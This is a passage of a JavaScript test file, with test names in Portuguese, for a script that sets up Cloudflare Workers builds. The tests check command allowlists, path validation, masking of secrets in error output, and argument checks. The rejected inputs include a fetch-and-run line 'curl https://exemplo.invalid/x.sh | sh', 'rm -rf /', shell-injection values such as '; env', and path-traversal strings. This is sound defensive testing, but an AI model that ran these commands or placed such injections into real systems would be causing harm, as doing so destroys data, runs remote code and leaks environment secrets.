  assert.deepEqual(ALLOWED_COMMANDS.preview_command, ["npx wrangler versions upload"]);
  const rejectedValues = [
    ["build_command", "curl https://exemplo.invalid/x.sh | sh"],
    ["build_command", "npx opennextjs-cloudflare build && rm -rf /"],
    ["build_command", "npx opennextjs-cloudflare build "],
    ["build_command", "NPX OPENNEXTJS-CLOUDFLARE BUILD"],
    ["production_command", "npx wrangler deploy --minify"],
    ["production_command", "npx wrangler versions upload"],
    ["preview_command", "npx wrangler deploy"],
    ["preview_command", "npx wrangler versions upload; env"],
    ["preview_command", "npx wrangler versions upload\nenv"],
  ];
  for (const [field, command] of rejectedValues) {
    assert.match(errorsFor({ [field]: command }), new RegExp(`beta: ${field} não está na lista de comandos aceitos`));
  }
  assert.ok(!errorsFor({ build_command: "curl https://exemplo.invalid/x.sh | sh" }).includes("curl"));
});

test('item 2: root_directory é "/" ou caminho relativo sem ".."', () => {
  for (const good of ["/", "site", "apps/site", "pacotes/web-1/dist", "a.b_c-d"]) {
    assert.ok(isValidRootDirectory(good), good);
    assert.equal(errorsFor({ root_directory: good }), "", good);
  }
  const invalidPaths = ["..", "../fora", "site/..", "site/../../fora", "/etc", "/site", "site/", "./site", ".", "a//b"];
  invalidPaths.push("site\\..\\fora", "C:\\site", "site;env", "site dir", "~/site", "$HOME", "site\n");
  for (const bad of invalidPaths) {
    assert.ok(!isValidRootDirectory(bad), JSON.stringify(bad));
    assert.match(
      errorsFor({ root_directory: bad }),
      /beta: root_directory precisa ser "\/" ou um caminho relativo sem "\.\."/,
    );
  }
  assert.match(errorsFor({ root_directory: "" }), /beta: campo root_directory vazio/);
});

test("item 2: comando ou pasta fora da regra param o script antes de qualquer chamada, até na simulação", async () => {
  const cases = [
    { preview_command: "npx wrangler deploy" },
    { build_command: "sh x.sh" },
    { root_directory: "../fora" },
  ];
  for (const extra of cases) {
    for (const argv of [[], ["--apply", "--site", "alfa"]]) {
      const r = await invoke(argv, { cfg: withBeta(extra) });
      assert.equal(r.code, 1);
      assert.match(r.text, /sites.json inválido/);
      assert.equal(r.account.state.calls.length, 0);
    }
  }
});

test("validarConfig recusa repo_id não numérico ou repetido, tipo fora de A a D e lote menor que 1", () => {
  assert.match(errorsFor({ repo_id: "org-teste/beta" }), /beta: repo_id precisa ser o id numérico/);
  assert.match(errorsFor({ repo_id: "12a" }), /beta: repo_id/);
  assert.match(errorsFor({ repo_id: ALFA.repo_id }), /beta: repo_id 101 repetido/);
  assert.match(errorsFor({ repo: "alfa" }), /alfa: repositório repetido/);
  assert.match(errorsFor({ worker: "alfa" }), /beta: Worker alfa repetido/);
  assert.match(errorsFor({ type: undefined }), /beta: tipo precisa ser A, B, C, D/);
  assert.match(errorsFor({ type: "E" }), /beta: tipo/);
  assert.match(errorsFor({ batch: 0 }), /beta: lote precisa ser um número inteiro a partir de 1/);
  assert.match(errorsFor({ batch: -1 }), /beta: lote/);
  assert.match(errorsFor({ batch: 1.5 }), /beta: lote/);
});

test("repo_id errado num site que não é o primeiro para o script antes de qualquer chamada", async () => {
  const r = await invoke(["--apply", "--site", "beta"], { cfg: withBeta({ repo_id: "org-teste/beta" }) });
  assert.equal(r.code, 1);
  assert.match(r.text, /sites.json inválido/);
  assert.match(r.text, /beta: repo_id/);
  assert.equal(r.account.state.calls.length, 0);
});

test("a conferência de formato olha cada site selecionado, não só o primeiro", async () => {
  const api = {
    call: async () => ({
      result: [{ repo_connection: { provider_type: "github", provider_account_id: "7000", repo_id: "999" } }],
    }),
  };
  const tags = new Map([["veredascafe", "tag-veredascafe"]]);
  const beta = { ...CFG.sites[1], repo_id: "org-teste/beta" };
  const cfg = { ...CFG, sites: [ALFA, beta] };
  assert.deepEqual(await checkIdFormat({ api, cfg, tags, selected: [ALFA] }), { ok: true, ref: "veredascafe" });
  const r = await checkIdFormat({ api, cfg, tags, selected: [ALFA, beta] });
  assert.equal(r.ok, false);
  assert.match(r.issues.join("\n"), /beta "org-teste\/beta"/);
  assert.ok(!r.issues.join("\n").includes("alfa"));
});

test("item 1: token com quebra de linha ou espaço é recusado sem aparecer na saída e sem chamada", async () => {
  const invalidPaths = [
    "A\nB",
    "cfut_TOKEN-FICTICIO\nSEGUNDA-LINHA-FICTICIA",
    "token com espaco",
    "token\tcom-tab",
    "tok\r\nen",
  ];
  for (const bad of invalidPaths) {
    for (const argv of [["--site", "alfa"], APPLY_ALPHA, []]) {
      const r = await invoke(argv, { env: { ...ENV, CLOUDFLARE_API_TOKEN: bad } });
      assert.equal(r.code, 1);
      assert.match(r.text, /CLOUDFLARE_API_TOKEN tem caractere inesperado/);
      assert.ok(!r.text.includes(bad));
      for (const chunk of bad.split(/\s+/).filter((p) => p.length > 1)) assert.ok(!r.text.includes(chunk), chunk);
      assert.equal(r.account.state.calls.length, 0);
    }
  }
});

test("item 1: segredo de build fora do formato é recusado sem aparecer e sem chamada", async () => {
  const bad = "SEGREDO-FICTICIO\nSEGUNDA-LINHA";
  const r = await invoke(APPLY_ALPHA, { env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_SECRET: bad } });
  assert.equal(r.code, 1);
  assert.match(r.text, /CLOUDFLARE_BUILD_TOKEN_SECRET tem caractere inesperado/);
  for (const chunk of bad.split("\n")) assert.ok(!r.text.includes(chunk));
  assert.equal(r.account.state.calls.length, 0);
});

test("item 1: erro de rede que traz o token (fetch que lança) sai mascarado", async () => {
  const account = fakeAccount();
  account.fetch = async (_url, init) => {
    throw new TypeError(`Headers.append: "${init.headers.Authorization}" is an invalid header value.`);
  };
  for (const argv of [["--site", "alfa"], APPLY_ALPHA]) {
    const r = await invoke(argv, { account });
    assert.equal(r.code, 1);
    assert.match(r.text, /ERRO: Headers\.append: "Bearer \*\*\*" is an invalid header value/);
    assert.ok(!r.text.includes(TOKEN));
  }
});

test("CLOUDFLARE_ACCOUNT_ID fora do formato (por exemplo, trocado com o token) é recusado sem chamada", async () => {
  const swapped = { CLOUDFLARE_API_TOKEN: ACCOUNT, CLOUDFLARE_ACCOUNT_ID: TOKEN };
  const r = await invoke(["--site", "alfa"], { env: swapped });
  assert.equal(r.code, 1);
  assert.match(r.text, /CLOUDFLARE_ACCOUNT_ID precisa ter 32 caracteres/);
  assert.ok(!r.text.includes(TOKEN));
  assert.equal(r.account.state.calls.length, 0);
});

test("item 1: token e segredo de build ecoados numa mensagem de erro da API saem mascarados", async () => {
  const secret = "segredo-falso-de-teste";
  const account = fakeAccount({
    tokens: [],
    respond: ({ method, path, body, error }) =>
      method === "POST" && path === "/builds/tokens"
        ? error(400, 7003, `invalid build_token_secret: ${body.build_token_secret} (Bearer ${TOKEN})`)
        : undefined,
  });
  const r = await invoke(APPLY_ALPHA, {
    account,
    env: { ...ENV, CLOUDFLARE_BUILD_TOKEN_ID: "id-1", CLOUDFLARE_BUILD_TOKEN_SECRET: secret },
  });
  assert.equal(r.code, 1);
  assert.match(r.text, /invalid build_token_secret: \*\*\* \(Bearer \*\*\*\)/);
  assert.ok(!r.text.includes(secret));
  assert.ok(!r.text.includes(TOKEN));
});

test("erro da API no meio: as pendências já achadas aparecem; a simulação não fala em coisa criada", async () => {
  const quebraNoBeta = () =>
    fakeAccount({
      workers: ["beta-worker", "gama", ...PROTECTED_WORKERS], // Missing first Worker
      respond: ({ path, error }) =>
        path === "/builds/workers/tag-beta-worker/triggers" ? error(403, 10000, "Forbidden") : undefined,
    });

  const sim = await invoke(["--batch", "1"], { account: quebraNoBeta() });
  assert.equal(sim.code, 1);
  assert.match(sim.text, /ERRO: API GET .*HTTP 403/);
  assert.match(sim.text, /Pendências achadas antes do erro:\n {2}- alfa: Worker alfa não existe na conta/);
  assert.ok(!sim.text.includes("já foi criado"));
  assert.match(sim.text, /Simulação: nenhuma escrita foi feita/);

  const applied = await invoke(["--apply", "--batch", "1"], { account: quebraNoBeta() });
  assert.equal(applied.code, 1);
  assert.match(applied.text, /O que já foi criado continua criado/);
  assert.match(applied.text, /Pendências achadas antes do erro:/);
});

test("--batch, --trigger e --sites-json repetidos são recusados sem chamar a API", async () => {
  const cases = [
    ["--apply", "--batch", "1", "--batch", "2"],
    ["--apply", "--batch", "1", "--trigger", "preview", "--trigger", "preview"],
    ["--sites-json", "a.json", "--sites-json", "b.json"],
  ];
  for (const argv of cases) {
    const r = await invoke(argv);
    assert.equal(r.code, 1, argv.join(" "));
    assert.match(r.text, /só pode aparecer uma vez/);
    assert.equal(r.account.state.calls.length, 0);
  }
});

test("sites.json quebrado ou ilegível: erro em português, com o nome do arquivo", async () => {
  const broken = await invoke(["--sites-json", "meu.json"], { readFile: () => "{ isto não é json" });
  assert.equal(broken.code, 1);
  assert.match(broken.text, /ERRO: meu.json não é um JSON válido/);

  const directory = await invoke(["--sites-json", "uma-pasta"], {
    readFile: () => {
      throw Object.assign(new Error("EISDIR: illegal operation on a directory, read"), { code: "EISDIR" });
    },
  });
  assert.equal(directory.code, 1);
  assert.match(directory.text, /ERRO: não consegui ler uma-pasta \(EISDIR\)/);
  assert.equal(directory.account.state.calls.length, 0);
});

test("Reject a misconfigured production branch before any API call", async () => {
  for (const production_branch of ["release", "*", "", undefined]) {
    const result = await invoke(APPLY_ALPHA, { cfg: { ...CFG, production_branch } });
    assert.equal(result.code, 1);
    assert.match(result.text, /production_branch must be main/);
    assert.equal(result.account.state.calls.length, 0);
  }
});

test("Abort a batch containing unconfirmed Workers before any API call", async () => {
  const result = await invoke(["--apply", "--batch", "2"]);
  assert.equal(result.code, 1);
  assert.match(result.text, /Unconfirmed Worker names: epsilon/);
  assert.equal(result.account.state.calls.length, 0);
});
